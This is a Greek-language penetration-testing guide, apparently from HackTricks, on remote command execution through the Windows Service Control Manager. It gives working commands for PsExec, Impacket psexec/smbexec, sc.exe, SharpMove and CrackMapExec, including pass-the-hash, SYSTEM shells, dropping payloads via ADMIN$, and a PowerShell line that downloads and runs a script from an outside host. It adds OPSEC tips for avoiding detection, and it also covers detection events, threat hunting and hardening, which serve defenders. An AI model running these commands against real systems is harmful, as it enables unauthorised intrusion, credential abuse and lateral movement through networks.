# <span class="translation-source-anchor" id="remote-service-execution-psexec-winexec-scexec-smbexec-scmexec"></span>Απομακρυσμένη εκτέλεση υπηρεσίας (PsExec, WinExec, ScExec, SMBExec, SCMExec)

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-do-they-work"></span>Πώς λειτουργούν

Αυτές οι τεχνικές εκμεταλλεύονται εξ αποστάσεως το Windows Service Control Manager (SCM) μέσω SMB/RPC για την εκτέλεση εντολών σε έναν υπολογιστή-στόχο. Το Service Control Manager Remote Protocol (SCMR) είναι η διεπαφή που βασίζεται σε RPC για τη ρύθμιση και τον έλεγχο υπηρεσιών Windows σε απομακρυσμένο υπολογιστή. Με επαρκή δικαιώματα, ένας χειριστής μπορεί να δημιουργήσει ή να αναδιαμορφώσει μια υπηρεσία της οποίας η διαδρομή δυαδικού αρχείου περιέχει μια εντολή και στη συνέχεια να εκκινήσει την υπηρεσία για να την εκτελέσει εξ αποστάσεως.<sup>[[5]](#references)</sup> Η συνήθης ροή είναι:

1. Πραγματοποιήστε έλεγχο ταυτότητας στον στόχο μέσω SMB/RPC (TCP/445)· αποκτήστε πρόσβαση στο κοινόχρηστο στοιχείο ADMIN$ όταν η επιλεγμένη παραλλαγή χρειάζεται να τοποθετήσει εκεί ένα αρχείο ή να ανακτήσει έξοδο.
2. Αντιγράψτε ένα εκτελέσιμο αρχείο ή ορίστε μια γραμμή εντολών LOLBAS που θα εκτελέσει η υπηρεσία.
3. Δημιουργήστε απομακρυσμένα μια υπηρεσία μέσω SCM (MS-SCMR μέσω \PIPE\svcctl) που δείχνει σε αυτήν την εντολή ή το δυαδικό αρχείο.
4. Εκκινήστε την υπηρεσία για να εκτελεστεί το ωφέλιμο φορτίο και, προαιρετικά, καταγράψτε την είσοδο/έξοδο μέσω επώνυμου σωλήνα.
5. Διακόψτε την υπηρεσία και καθαρίστε τα ίχνη (διαγράψτε την υπηρεσία και τυχόν αποθηκευμένα δυαδικά αρχεία).

Requirements/prereqs:
- Τοπικός διαχειριστής στον στόχο (SeCreateServicePrivilege) ή ρητά δικαιώματα δημιουργίας υπηρεσίας στον στόχο.
- Η SMB (445) πρέπει να είναι προσβάσιμη και η απομακρυσμένη διαχείριση υπηρεσιών να επιτρέπεται από το τείχος προστασίας του υπολογιστή· το ADMIN$ πρέπει να είναι διαθέσιμο για τις παραλλαγές που το χρησιμοποιούν για την τοποθέτηση αρχείου ή την ανάκτηση εξόδου.
- Απομακρυσμένοι περιορισμοί UAC: με τοπικούς λογαριασμούς, το φιλτράρισμα διακριτικών μπορεί να εμποδίσει την πρόσβαση διαχειριστή μέσω δικτύου, εκτός αν χρησιμοποιείται ο ενσωματωμένος λογαριασμός Administrator ή η ρύθμιση LocalAccountTokenFilterPolicy=1.
- Kerberos έναντι NTLM: η χρήση ονόματος υπολογιστή/FQDN ενεργοποιεί το Kerberos· η σύνδεση μέσω IP συχνά καταλήγει σε NTLM (και μπορεί να αποκλειστεί σε περιβάλλοντα με ενισχυμένη ασφάλεια).

Αν δεν έχει καθοριστεί λογαριασμός υπηρεσίας, το `CreateService` χρησιμοποιεί τον `LocalSystem`, ο οποίος διαθέτει εκτεταμένα τοπικά δικαιώματα. Αυτό εξηγεί τον μεγάλο αντίκτυπο της επιτυχούς εκτέλεσης μέσω SCM. Δεν απενεργοποιεί εγγενώς το UAC ή το Microsoft Defender: ο καλών εξακολουθεί να χρειάζεται απομακρυσμένα δικαιώματα SCM, και τα στοιχεία ελέγχου τερματικών συσκευών μπορούν να επιθεωρήσουν ή να αποκλείσουν την υπηρεσία ή το ωφέλιμο φορτίο.<sup>[[7]](#references)</sup><sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="manual-scexecwinexec-via-scexe"></span>Χειροκίνητο ScExec/WinExec μέσω sc.exe

Ακολουθεί μια ελάχιστη προσέγγιση δημιουργίας υπηρεσίας. Το είδωλο της υπηρεσίας μπορεί να είναι ένα αποθηκευμένο EXE ή ένα εργαλείο LOLBAS όπως το cmd.exe ή το powershell.exe.

```cmd
:: Execute a one-liner without dropping a binary
sc.exe \\TARGET create HTSvc binPath= "cmd.exe /c whoami > C:\\Windows\\Temp\\o.txt" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc

:: Drop a payload to ADMIN$ and execute it (example path)
copy payload.exe \\TARGET\ADMIN$\Temp\payload.exe
sc.exe \\TARGET create HTSvc binPath= "C:\\Windows\\Temp\\payload.exe" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc
```

Notes:
- Αναμένετε σφάλμα χρονικού ορίου κατά την εκκίνηση ενός EXE που δεν είναι υπηρεσία· η εκτέλεση πραγματοποιείται κανονικά.
- Για καλύτερη OPSEC, προτιμήστε εντολές χωρίς αρχεία (cmd /c, powershell -enc) ή διαγράψτε τα αποθηκευμένα τεχνουργήματα.

Βρείτε αναλυτικότερα βήματα στο: https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="tooling-and-examples"></span>Εργαλεία και παραδείγματα

### <span class="translation-source-anchor" id="sysinternals-psexecexe"></span>Το PsExec.exe του Sysinternals

- Κλασικό εργαλείο διαχείρισης που χρησιμοποιεί SMB για να αντιγράψει το PSEXESVC.exe στο ADMIN$, εγκαθιστά μια προσωρινή υπηρεσία (προεπιλεγμένη ονομασία PSEXESVC) και διαμεσολαβεί την είσοδο/έξοδο μέσω επώνυμων σωλήνων.
- Παραδείγματα χρήσης:<sup>[[1]](#references)</sup>

```cmd
:: Interactive SYSTEM shell on remote host
PsExec64.exe -accepteula \\HOST -s -i cmd.exe

:: Run a command as a specific domain user
PsExec64.exe -accepteula \\HOST -u DOMAIN\user -p 'Passw0rd!' cmd.exe /c whoami /all

:: Customize the service name for OPSEC (-r)
PsExec64.exe -accepteula \\HOST -r WinSvc$ -s cmd.exe /c ipconfig
```

- Μπορείτε να το εκκινήσετε απευθείας από το Sysinternals Live μέσω WebDAV:

```cmd
\\live.sysinternals.com\tools\PsExec64.exe -accepteula \\HOST -s cmd.exe /c whoami
```

OPSEC
- Καταγράφει συμβάντα εγκατάστασης/απεγκατάστασης υπηρεσίας (το όνομα της υπηρεσίας είναι συχνά PSEXESVC, εκτός αν χρησιμοποιηθεί το -r) και δημιουργεί το C:\Windows\PSEXESVC.exe κατά την εκτέλεση.

### <span class="translation-source-anchor" id="impacket-psexecpy-psexec-like"></span>Impacket psexec.py (τύπου PsExec)

- Χρησιμοποιεί μια ενσωματωμένη υπηρεσία τύπου RemCom. Αντιγράφει ένα προσωρινό δυαδικό αρχείο υπηρεσίας (συνήθως με τυχαιοποιημένο όνομα) μέσω του ADMIN$, δημιουργεί μια υπηρεσία (συχνά με προεπιλεγμένο όνομα RemComSvc) και διαμεσολαβεί την είσοδο/έξοδο μέσω ενός επώνυμου σωλήνα.

```bash
# Password auth
psexec.py DOMAIN/user:Password@HOST cmd.exe

# Pass-the-Hash
psexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST cmd.exe

# Kerberos (use tickets in KRB5CCNAME)
psexec.py -k -no-pass -dc-ip 10.0.0.10 DOMAIN/user@host.domain.local cmd.exe

# Change service name and output encoding
psexec.py -service-name HTSvc -codec utf-8 DOMAIN/user:Password@HOST powershell -nop -w hidden -c "iwr http://10.10.10.1/a.ps1|iex"
```

Στο Kali, τα παραδείγματα του Impacket μπορεί να βρίσκονται στη διαδρομή `/usr/share/doc/python3-impacket/examples/`. Αν δεν δοθεί κωδικός πρόσβασης, το εργαλείο ζητά να εισαγάγετε έναν. Η επιλογή `-k` του Impacket ζητά έλεγχο ταυτότητας Kerberos αντί για NTLM, συνήθως χρησιμοποιώντας την τρέχουσα προσωρινή μνήμη διαπιστευτηρίων ή τα διαπιστευτήρια που έχουν δοθεί.

```bash
#If no password is provided, it will be prompted
./psexec.py [[domain/]username[:password]@]<targetName or address>
./psexec.py -hashes <LM:NT> administrator@10.10.10.103 #Pass-the-Hash
psexec \\192.168.122.66 -u Administrator -p 123456Ww
psexec \\192.168.122.66 -u Administrator -p '<password>' # Sysinternals PsExec password authentication
```

Τεκμήρια
- Προσωρινό EXE στο C:\Windows\ (8 τυχαίοι χαρακτήρες). Το προεπιλεγμένο όνομα της υπηρεσίας είναι RemComSvc, εκτός αν παρακαμφθεί.

### Impacket smbexec.py (SMBExec)

- Δημιουργεί μια προσωρινή υπηρεσία που εκκινεί το cmd.exe και χρησιμοποιεί έναν επώνυμο σωλήνα για είσοδο/έξοδο. Γενικά αποφεύγει την αντιγραφή ενός πλήρους φορτίου EXE· η εκτέλεση εντολών είναι ημι-διαδραστική.

```bash
smbexec.py DOMAIN/user:Password@HOST
smbexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral και SharpMove

- Το [SharpLateral](https://github.com/mertdas/SharpLateral) (C#) υλοποιεί διάφορες μεθόδους πλευρικής μετακίνησης, συμπεριλαμβανομένης της εκτέλεσης μέσω υπηρεσίας.

```cmd
SharpLateral.exe redexec HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe.exe malware.exe ServiceName
```

- Το [SharpMove](https://github.com/0xthirteen/SharpMove) υποστηρίζει απομακρυσμένη εκτέλεση με έλεγχο ταυτότητας μέσω SCM και διάφορων άλλων μηχανισμών των Windows, συμπεριλαμβανομένης της τροποποίησης/δημιουργίας υπηρεσιών.

```cmd
SharpMove.exe action=modsvc computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true servicename=TestService
SharpMove.exe action=startservice computername=remote.host.local servicename=TestService
```

- Μπορείτε επίσης να χρησιμοποιήσετε το CrackMapExec για εκτέλεση μέσω διαφορετικών backend (psexec/smbexec/wmiexec):

```bash
cme smb HOST -u USER -p PASS -x "whoami" --exec-method psexec
cme smb HOST -u USER -H NTHASH -x "ipconfig /all" --exec-method smbexec
```

#### <span class="translation-source-anchor" id="scmexec-with-sharpmove"></span>SCMExec με SharpMove

Η ενέργεια SCM δημιουργεί μια υπηρεσία με όνομα `WindowsDebug` και την κατευθύνει σε ένα φορτίο που υπάρχει ήδη στον απομακρυσμένο υπολογιστή.<sup>[[6]](#references)</sup>

```powershell
SharpMove.exe action=scm computername=remote.host.local command="C:\windows\temp\payload.exe" servicename=WindowsDebug amsi=true
```

## <span class="translation-source-anchor" id="opsec-detection-and-artifacts"></span>OPSEC, ανίχνευση και τεκμήρια

Τυπικά τεκμήρια στον υπολογιστή/στο δίκτυο κατά τη χρήση τεχνικών τύπου PsExec:
- Συμβάντα Security 4624 (Τύπος σύνδεσης 3) και 4672 (Ειδικά δικαιώματα) στον προορισμό για τον λογαριασμό διαχειριστή που χρησιμοποιήθηκε.
- Συμβάντα Security 5140/5145 για κοινόχρηστους φακέλους αρχείων και λεπτομερή συμβάντα κοινόχρηστων φακέλων, που δείχνουν πρόσβαση στο ADMIN$ και δημιουργία/εγγραφή δυαδικών αρχείων υπηρεσίας (π.χ. PSEXESVC.exe ή τυχαίο αρχείο .exe 8 χαρακτήρων).
- Το **System** 7045 από το Service Control Manager για την εγκατάσταση υπηρεσίας στον προορισμό: ονόματα όπως PSEXESVC, RemComSvc ή προσαρμοσμένα (`-r` / `-service-name`). Αυτό αποδεικνύει ότι εγκαταστάθηκε μια υπηρεσία, όχι ότι εκτελέστηκε το αρχείο εικόνας της. Συσχετίστε τη χρονική σήμανση και τη διαδρομή εικόνας του με συμβάντα διεργασιών ή με μια αντίστοιχη καταχώριση prefetch εικόνας υπηρεσίας, εφόσον είναι διαθέσιμη.<sup>[[4]](#references)</sup>
- Sysmon 1 (Δημιουργία διεργασίας) για το services.exe ή την εικόνα της υπηρεσίας, 3 (Σύνδεση δικτύου), 11 (Δημιουργία αρχείου) στο C:\Windows\, 17/18 (Δημιουργήθηκε/Συνδέθηκε διοχετευτικός σωλήνας) για διοχετευτικούς σωλήνες όπως \\.\pipe\psexesvc, \\.\pipe\remcom_*, ή τυχαιοποιημένα αντίστοιχα.
- Τεχνούργημα μητρώου για την EULA του Sysinternals: HKCU\Software\Sysinternals\PsExec\EulaAccepted=0x1 στον σταθμό εργασίας του χειριστή (εφόσον δεν έχει κατασταλεί).

Ιδέες για αναζήτηση απειλών
- Ειδοποιήστε για εγκαταστάσεις υπηρεσιών όπου το ImagePath περιλαμβάνει cmd.exe /c, powershell.exe ή θέσεις TEMP.
- Αναζητήστε δημιουργίες διεργασιών όπου το ParentImage είναι C:\Windows\PSEXESVC.exe ή παιδιά του services.exe που εκτελούνται ως LOCAL SYSTEM και εκτελούν κελύφη.
- Επισημάνετε επώνυμους διοχετευτικούς σωλήνες που τελειώνουν σε -stdin/-stdout/-stderr ή γνωστά ονόματα διοχετευτικών σωλήνων κλώνων PsExec.

## <span class="translation-source-anchor" id="troubleshooting-common-failures"></span>Αντιμετώπιση συνηθισμένων αποτυχιών
- Δεν επιτρέπεται η πρόσβαση (5) κατά τη δημιουργία υπηρεσιών: δεν είστε πραγματικά τοπικός διαχειριστής, ισχύουν περιορισμοί απομακρυσμένης πρόσβασης UAC για τοπικούς λογαριασμούς ή υπάρχει προστασία EDR κατά της αλλοίωσης στη διαδρομή του δυαδικού αρχείου της υπηρεσίας.
- `The network path was not found (53)` ή δεν ήταν δυνατή η σύνδεση στο ADMIN$: το τείχος προστασίας αποκλείει SMB/RPC ή τα κοινόχρηστα στοιχεία διαχείρισης είναι απενεργοποιημένα.
- Το Kerberos αποτυγχάνει αλλά το NTLM είναι αποκλεισμένο: συνδεθείτε χρησιμοποιώντας όνομα κεντρικού υπολογιστή/FQDN (όχι IP), βεβαιωθείτε ότι υπάρχουν τα κατάλληλα SPN ή παρέχετε -k/-no-pass μαζί με εισιτήρια όταν χρησιμοποιείτε το Impacket.
- Η εκκίνηση της υπηρεσίας λήγει λόγω χρονικού ορίου, αλλά το payload εκτελέστηκε: αυτό είναι αναμενόμενο αν δεν πρόκειται για πραγματικό δυαδικό αρχείο υπηρεσίας· καταγράψτε την έξοδο σε αρχείο ή χρησιμοποιήστε το smbexec για ζωντανή είσοδο/έξοδο.

## <span class="translation-source-anchor" id="hardening-notes"></span>Σημειώσεις ενίσχυσης ασφάλειας
- Τα Windows 11 24H2 και Windows Server 2025 απαιτούν από προεπιλογή υπογραφή SMB για εξερχόμενες συνδέσεις (και για εισερχόμενες στα Windows 11). Αυτό δεν διακόπτει τη νόμιμη χρήση του PsExec με έγκυρα διαπιστευτήρια, αλλά αποτρέπει την κατάχρηση αναμετάδοσης SMB χωρίς υπογραφή και μπορεί να επηρεάσει συσκευές που δεν υποστηρίζουν υπογραφή.<sup>[[2]](#references)</sup>
- Ο νέος αποκλεισμός NTLM από το πρόγραμμα-πελάτη SMB (Windows 11 24H2/Server 2025) μπορεί να αποτρέψει την εφεδρική χρήση NTLM κατά τη σύνδεση μέσω IP ή σε διακομιστές χωρίς Kerberos. Σε ενισχυμένα περιβάλλοντα αυτό θα διακόψει το PsExec/SMBExec που βασίζεται σε NTLM· χρησιμοποιήστε Kerberos (όνομα κεντρικού υπολογιστή/FQDN) ή ρυθμίστε εξαιρέσεις, αν είναι πράγματι απαραίτητο.<sup>[[2]](#references)</sup>
- Αρχή των ελάχιστων προνομίων: περιορίστε στο ελάχιστο τη συμμετοχή στην ομάδα τοπικών διαχειριστών, προτιμήστε Just-in-Time/Just-Enough Admin, εφαρμόστε το LAPS και παρακολουθείτε/ενεργοποιήστε ειδοποιήσεις για εγκαταστάσεις υπηρεσιών 7045.

## <span class="translation-source-anchor" id="see-also"></span>Δείτε επίσης

- Απομακρυσμένη εκτέλεση με βάση το WMI (συχνά με λιγότερα αρχεία):

{{#ref}}
./wmiexec.md
{{#endref}}

- Απομακρυσμένη εκτέλεση με βάση το WinRM:

{{#ref}}
./winrm.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [PsExec - Sysinternals | Microsoft Learn](https://learn.microsoft.com/sysinternals/downloads/psexec)
- [2] [Ενίσχυση της ασφάλειας SMB στα Windows Server 2025 και Windows 11](https://techcommunity.microsoft.com/blog/filecab/smb-security-hardening-in-windows-server-2025--windows-11/4226591)
- [3] [Χρήση διαπιστευτηρίων για την παραβίαση υπολογιστών Windows - Μέρος 2 (PSExec και υπηρεσίες)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/)
- [4] [Microsoft – Αντιμετώπιση μη αναμενόμενων επανεκκινήσεων με χρήση αρχείων καταγραφής συμβάντων συστήματος](https://learn.microsoft.com/en-us/troubleshoot/windows-server/performance/troubleshoot-unexpected-reboots-system-event-logs)
- [5] [Microsoft Open Specifications - Επισκόπηση του πρωτοκόλλου απομακρυσμένης διαχείρισης υπηρεσιών](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-scmr/d5bd5712-fa64-44bf-9433-3651f6a5ce97)
- [6] [GitHub - SharpMove](https://github.com/0xthirteen/SharpMove)
- [7] [Microsoft Learn - Λογαριασμός LocalSystem](https://learn.microsoft.com/en-us/windows/win32/services/localsystem-account)
- [8] [Microsoft Learn - Συνάρτηση `CreateService`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicea)

{{#include ../../banners/hacktricks-training.md}}
